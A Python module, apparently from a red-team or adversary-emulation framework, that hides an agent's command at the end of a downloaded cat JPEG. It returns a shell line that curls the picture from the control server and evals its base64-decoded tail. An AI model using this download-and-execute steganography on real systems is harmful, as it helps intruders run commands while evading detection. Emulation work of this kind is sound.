from os import path

import requests

from app.utility.base_obfuscator import BaseObfuscator

REQUEST_TIMEOUT = 30


class Obfuscation(BaseObfuscator):
    """Hides a command at the end of a picture that the agent downloads from the server. It works with sh only."""

    @property
    def supported_platforms(self):
        return dict(
            darwin=['sh'],
            linux=['sh']
        )

    """ EXECUTORS """

    def sh(self, link):
        """Make a picture with the command at its end in data/payloads, unless this step has one already.

        :param link: step with the command in base64
        :return: command that downloads the picture and runs its end
        :raises requests.RequestException: if the server cannot get a picture from the web
        """
        if not path.isfile('data/payloads/meow-%s.jpg' % link.id):
            response = requests.get('https://aws.random.cat/meow', verify=True, timeout=REQUEST_TIMEOUT)
            response.raise_for_status()
            data = response.json()
            img_response = requests.get(data['file'], verify=True, timeout=REQUEST_TIMEOUT)
            img_response.raise_for_status()
            with open('data/payloads/meow-%s.jpg' % link.id, 'wb') as meow:
                meow.write(img_response.content)
                meow.write(str.encode(link.command))
        return 'curl -s -X POST -H "file:meow-%s.jpg" %s/file/download > meow-%s.jpg;eval $(tail -c %s meow-%s.jpg | base64 --decode)' \
               % (link.id, self.get_config(prop='app.contact.http'), link.id, len(link.command), link.id)
